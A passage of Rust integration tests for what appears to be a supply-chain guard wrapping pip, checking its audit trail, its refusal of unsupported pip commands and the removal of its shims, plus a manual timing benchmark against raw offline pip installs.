        .args(["install", "-r", "requirements.txt", "--target"])
        .arg(&target)
        .output()
        .unwrap();
    assert_code(&output, 0);
    assert_eq!(import_value(&target, "fixture"), "approved");

    // Audit trail covers the whole guarded install, in order.
    let scopes: Vec<String> = audit(home_dir.path())
        .iter()
        .filter_map(|v| v["scope"].as_str().map(str::to_owned))
        .filter(|s| s.starts_with("pip_install"))
        .collect();
    assert_eq!(
        scopes,
        [
            "pip_install_assessment",
            "pip_install_release",
            "pip_install_authorization",
            "pip_install_exit"
        ]
    );

    // Unsupported pip surface through the shim refuses clearly.
    let output = Command::new("pip")
        .current_dir(project.path())
        .env_clear()
        .env("HOME", home_dir.path())
        .env("ZOLI_HOME", home_dir.path())
        .env("PATH", &path)
        .args(["download", "fixture==1.0"])
        .output()
        .unwrap();
    assert_code(&output, 2);
    assert!(
        !String::from_utf8_lossy(&output.stderr).is_empty(),
        "refusal must explain itself"
    );

    // Uninstall removes the shims.
    let output = command_for(home_dir.path(), project.path())
        .args(["--json", "shims", "uninstall", "--ci"])
        .output()
        .unwrap();
    assert_code(&output, 0);
    assert!(!shim_dir.exists());
}

/// Manual overhead measurement: guarded `wrap pip` versus raw pip
/// installing the same two-wheel hash-pinned set offline. The guard
/// adds feed verification, index acquisition, inspection, selection,
/// audit and rechecks; this records what that costs.
#[test]
#[ignore = "manual timing baseline; run with --ignored --nocapture"]
fn wrap_pip_overhead_versus_raw_pip() {
    let files = standard_files();
    let server = index(state(files.clone()));
    let home = home(vec![]);
    let project = tempfile::tempdir().unwrap();
    setup(home.path(), project.path(), &server, &files);
    // Raw pip baseline: same wheels, same requirements, offline.
    let wheelhouse = project.path().join("wheelhouse");
    std::fs::create_dir_all(&wheelhouse).unwrap();
    for (filename, bytes) in &files {
        std::fs::write(wheelhouse.join(filename), bytes).unwrap();
    }
    let median = |mut runs: Vec<u128>| {
        runs.sort_unstable();
        runs[runs.len() / 2]
    };
    let mut guarded = Vec::new();
    for index in 0..5 {
        let target = project.path().join(format!("vendor-{index}"));
        let start = std::time::Instant::now();
        let output = run(home.path(), project.path(), &target);
        guarded.push(start.elapsed().as_millis());
        assert_code(&output, 0);
    }
    let mut raw = Vec::new();
    for index in 0..5 {
        let target = project.path().join(format!("raw-{index}"));
        let start = std::time::Instant::now();
        let output = Command::new("pip")
            .current_dir(project.path())
            .env_clear()
            .env("HOME", home.path())
            .env("PATH", std::env::var_os("PATH").unwrap())
            .env("PIP_CONFIG_FILE", "/dev/null")
            .env("PIP_DISABLE_PIP_VERSION_CHECK", "1")
            .args([
                "install",
                "--no-index",
                "--find-links",
                wheelhouse.to_str().unwrap(),
                "--require-hashes",
                "--no-deps",
                "--only-binary=:all:",
                "--no-cache-dir",
                "-r",
                "requirements.txt",
                "--target",
            ])
            .arg(&target)
            .output()
            .unwrap();
        raw.push(start.elapsed().as_millis());
        assert_code(&output, 0);
    }
    println!(
        "wrap pip timing: guarded_runs_ms={guarded:?} median_ms={} raw_runs_ms={raw:?} median_ms={}",
        median(guarded.clone()),
        median(raw.clone())
    );
}
